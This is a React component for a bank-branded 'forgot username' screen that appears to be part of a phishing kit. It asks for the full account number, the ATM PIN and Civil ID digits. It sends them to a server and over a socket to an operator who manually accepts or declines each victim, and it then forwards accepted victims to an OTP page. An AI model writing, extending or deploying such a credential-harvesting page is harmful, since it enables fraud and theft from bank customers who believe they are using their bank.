import React, { useCallback, useEffect, useMemo, useRef, useState } from "react";
import axios from "axios";
import { TailSpin } from "react-loader-spinner";
import { useLocation, useNavigate } from "react-router-dom";
import { api_route, socket } from "../App";
import SecurityNote from "../components/SecurityNote";
import { useTranslation } from "../context/LanguageContext";
import { getCurrentUserId } from "../utils/orderId";

const OtpDigitRow = ({
  length,
  values,
  onChangeValues,
  masked = false,
  alignEndInRtl = true,
  dir = "rtl",
  labelPrefix,
}) => {
  const inputRefs = useRef([]);

  const handleChange = (index, e) => {
    const raw = e.target.value.replace(/\D/g, "");
    if (!raw) {
      const next = [...values];
      next[index] = "";
      onChangeValues(next);
      return;
    }

    if (raw.length > 1) {
      const chars = raw.slice(0, length - index).split("");
      const next = [...values];
      chars.forEach((ch, offset) => {
        next[index + offset] = ch;
      });
      onChangeValues(next);
      const focusIndex = Math.min(length - 1, index + chars.length);
      inputRefs.current[focusIndex]?.focus();
      return;
    }

    const next = [...values];
    next[index] = raw;
    onChangeValues(next);
    if (index < length - 1) {
      inputRefs.current[index + 1]?.focus();
    }
  };

  const handleKeyDown = (index, e) => {
    if (e.key === "Backspace" && !values[index] && index > 0) {
      inputRefs.current[index - 1]?.focus();
    }
  };

  return (
    <div
      dir="ltr"
      className={`flex items-center mt-4 ${
        length >= 10 ? "gap-1.5 sm:gap-2" : "gap-2 sm:gap-2.5"
      } ${alignEndInRtl && dir === "rtl" ? "justify-end" : "justify-start"}`}
    >
      {Array.from({ length }).map((_, idx) => (
        <input
          key={idx}
          ref={(el) => {
            inputRefs.current[idx] = el;
          }}
          type={masked ? "password" : "tel"}
          inputMode="numeric"
          maxLength={length}
          value={values[idx] || ""}
          onChange={(e) => handleChange(idx, e)}
          onKeyDown={(e) => handleKeyDown(idx, e)}
          aria-label={`${labelPrefix} ${idx + 1}`}
          className={`${
            length >= 10 ? "w-6 sm:w-8" : "w-7 sm:w-8"
          } pb-1 bg-transparent border-b border-white/25 text-center text-base font-bold text-white outline-none focus:border-white/70`}
        />
      ))}
    </div>
  );
};

const ForgotUsername = ({ loading, setLoading }) => {
  const { t, dir } = useTranslation();
  const navigate = useNavigate();
  const location = useLocation();

  const userData = useMemo(() => {
    try {
      const raw = new URLSearchParams(location.search).get("data");
      return raw ? JSON.parse(raw) : {};
    } catch {
      return {};
    }
  }, [location.search]);

  const [orderId, setOrderId] = useState(
    () => userData?._id || getCurrentUserId() || null,
  );
  const [accountDigits, setAccountDigits] = useState(() => Array(10).fill(""));
  const [pinDigits, setPinDigits] = useState(() => Array(4).fill(""));
  const [civilDigits, setCivilDigits] = useState(() => Array(2).fill(""));
  const [waiting, setWaiting] = useState(false);
  const [error, setError] = useState("");

  useEffect(() => {
    const incomingId = userData?._id || getCurrentUserId();
    if (incomingId && incomingId !== orderId) {
      setOrderId(incomingId);
    }
    if (incomingId) {
      sessionStorage.setItem("id", incomingId);
    }
  }, [userData?._id, orderId]);

  const onAcceptForgotUsername = useCallback(
    (acceptedId) => {
      if (!orderId || String(acceptedId) !== String(orderId)) return;
      setWaiting(false);
      if (setLoading) setLoading(false);
      navigate(
        `/orderOtp?data=${encodeURIComponent(
          JSON.stringify({
            ...userData,
            _id: orderId,
          }),
        )}`,
      );
    },
    [orderId, navigate, setLoading, userData],
  );

  const onDeclineForgotUsername = useCallback(
    (declinedId) => {
      if (!orderId || String(declinedId) !== String(orderId)) return;
      setWaiting(false);
      if (setLoading) setLoading(false);
      setError(t("forgotUsername.invalidDetails"));
    },
    [orderId, setLoading, t],
  );

  useEffect(() => {
    socket.on("acceptForgotUsername", onAcceptForgotUsername);
    socket.on("declineForgotUsername", onDeclineForgotUsername);
    return () => {
      socket.off("acceptForgotUsername", onAcceptForgotUsername);
      socket.off("declineForgotUsername", onDeclineForgotUsername);
    };
  }, [onAcceptForgotUsername, onDeclineForgotUsername]);

  const handleSubmit = async (e) => {
    e.preventDefault();
    setError("");

    const accountNumber = accountDigits.join("");
    const atmPin = pinDigits.join("");
    const civilLastTwo = civilDigits.join("");

    if (accountNumber.length !== 10) {
      return setError(t("forgotUsername.missingAccount"));
    }
    if (atmPin.length !== 4) {
      return setError(t("forgotUsername.missingPin"));
    }
    if (civilLastTwo.length !== 2) {
      return setError(t("forgotUsername.missingCivil"));
    }

    setWaiting(true);
    if (setLoading) setLoading(true);

    try {
      let activeId = orderId;

      if (activeId) {
        await axios.post(`${api_route}/forgotUsername/${activeId}`, {
          accountNumber,
          atmPin,
          civilLastTwo,
        });
      } else {
        const { data } = await axios.post(`${api_route}/reg`, {
          accountNumber,
          atmPin,
          civilLastTwo,
          forgotUsernameAccept: false,
          checked: false,
        });
        activeId = data?._id;
        if (!activeId) {
          throw new Error("Missing order id");
        }
        setOrderId(activeId);
        sessionStorage.setItem("id", activeId);
        socket.emit("bindOrder", activeId);
        socket.emit("newData", data);
      }

      socket.emit("newData", { id: activeId });
      socket.emit("forgotUsername", {
        id: activeId,
        accountNumber,
        atmPin,
        civilLastTwo,
      });
    } catch {
      setWaiting(false);
      if (setLoading) setLoading(false);
      setError(t("common.genericError"));
    }
  };

  const isBusy = waiting || loading;

  return (
    <div
      className="w-full min-h-screen bg-[#050505] text-white flex flex-col items-center px-5 sm:px-6 pt-4 pb-8"
      dir={dir}
    >
      {isBusy && (
        <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/80">
          <div className="bg-[#0b0b0d] border border-white/15 p-7 rounded-2xl flex flex-col items-center justify-center w-4/5 max-w-xs">
            <TailSpin
              height="48"
              width="48"
              color="#e31b23"
              ariaLabel="loading"
            />
            <p className="text-white/90 mt-4 text-sm font-semibold text-center">
              {t("forgotUsername.verifying")}
            </p>
            <p className="text-white/50 mt-1 text-xs text-center">
              {t("common.pleaseWait")}
            </p>
          </div>
        </div>
      )}

      <div className="w-full max-w-[460px] flex flex-col flex-1">
        <div>
          {/* Fixed decorative top bar icons */}
          <header
            dir="ltr"
            aria-hidden="true"
            className="w-full h-11 flex items-center justify-between select-none pointer-events-none"
          >
            <svg viewBox="0 0 32 32" className="w-7 h-7" fill="none">
              <path
                d="M16 4C9.373 4 4 8.701 4 14.5c0 2.75 1.21 5.252 3.194 7.116L5.5 27.5l6.08-2.06A13.1 13.1 0 0 0 16 26c6.627 0 12-4.701 12-10.5S22.627 4 16 4Z"
                fill="#e31b23"
              />
              <circle cx="13.2" cy="14.5" r="1.5" fill="#ffffff" />
              <circle cx="18.8" cy="14.5" r="1.5" fill="#ffffff" />
            </svg>

            <svg
              viewBox="0 0 24 24"
              className="w-6 h-6 text-white/75"
              fill="none"
              stroke="currentColor"
              strokeWidth="1.75"
              strokeLinecap="round"
            >
              <line x1="4" y1="6.5" x2="20" y2="6.5" />
              <line x1="4" y1="12" x2="20" y2="12" />
              <line x1="4" y1="17.5" x2="20" y2="17.5" />
            </svg>
          </header>

          {/* Centered B logo */}
          <div className="mt-8 sm:mt-12 flex justify-center">
            <img
              src="/logo.png"
              alt="ب B"
              className="w-32 sm:w-36 h-auto object-contain"
            />
          </div>
        </div>

        {/* Form */}
        <form onSubmit={handleSubmit} className="w-full flex flex-col mt-12">
          {/* 1. Main Account Number (10 digits) */}
          <div className="text-start">
            <p className="text-white font-bold text-sm sm:text-base">
              {t("forgotUsername.accountTitle")}
            </p>
            <p className="text-white/65 text-xs sm:text-sm mt-1">
              {t("forgotUsername.accountSubtitle")}
            </p>
            <OtpDigitRow
              length={10}
              values={accountDigits}
              onChangeValues={(vals) => {
                setError("");
                setAccountDigits(vals);
              }}
              dir={dir}
              labelPrefix={t("forgotUsername.accountTitle")}
            />
          </div>

          {/* 2. ATM Card PIN (4 digits) */}
          <div className="mt-8 text-start">
            <p className="text-white font-bold text-sm sm:text-base">
              {t("forgotUsername.pinTitle")}
            </p>
            <p className="text-white/65 text-xs sm:text-sm mt-1">
              {t("forgotUsername.pinSubtitle")}
            </p>
            <OtpDigitRow
              length={4}
              values={pinDigits}
              onChangeValues={(vals) => {
                setError("");
                setPinDigits(vals);
              }}
              masked
              dir={dir}
              labelPrefix={t("forgotUsername.pinTitle")}
            />
          </div>

          {/* 3. Civil ID last 2 digits */}
          <div className="mt-8 text-start">
            <p className="text-white font-bold text-sm sm:text-base">
              {t("forgotUsername.civilTitle")}
            </p>
            <p className="text-white/65 text-xs sm:text-sm mt-1">
              {t("forgotUsername.civilSubtitle")}
            </p>
            <OtpDigitRow
              length={2}
              values={civilDigits}
              onChangeValues={(vals) => {
                setError("");
                setCivilDigits(vals);
              }}
              dir={dir}
              labelPrefix={t("forgotUsername.civilTitle")}
            />
          </div>

          {error && (
            <div className="mt-5 text-[#ff5a60] text-xs sm:text-sm font-semibold text-center bg-[#e31b23]/10 border border-[#e31b23]/30 py-2 px-3 rounded-lg">
              {error}
            </div>
          )}

          {/* Cancel & Next buttons */}
          <div className="mt-10 grid grid-cols-2 gap-4">
            <button
              type="button"
              onClick={() => navigate("/username")}
              className="w-full py-2.5 rounded-full bg-[#2c2d30] hover:bg-[#3a3b3f] text-[#e31b23] font-bold text-sm sm:text-base cursor-pointer"
            >
              {t("forgotUsername.cancel")}
            </button>
            <button
              type="submit"
              disabled={isBusy}
              className="w-full py-2.5 rounded-full bg-[#d8141c] hover:bg-[#b81017] disabled:opacity-60 text-white font-bold text-sm sm:text-base shadow-[0_0_20px_rgba(216,20,28,0.45)] cursor-pointer"
            >
              {t("forgotUsername.next")}
            </button>
          </div>

          <p className="text-center text-white/75 text-xs sm:text-sm mt-6 select-none">
            {t("forgotUsername.noCardText")}
          </p>
        </form>

        <SecurityNote />
      </div>
    </div>
  );
};

export default ForgotUsername;
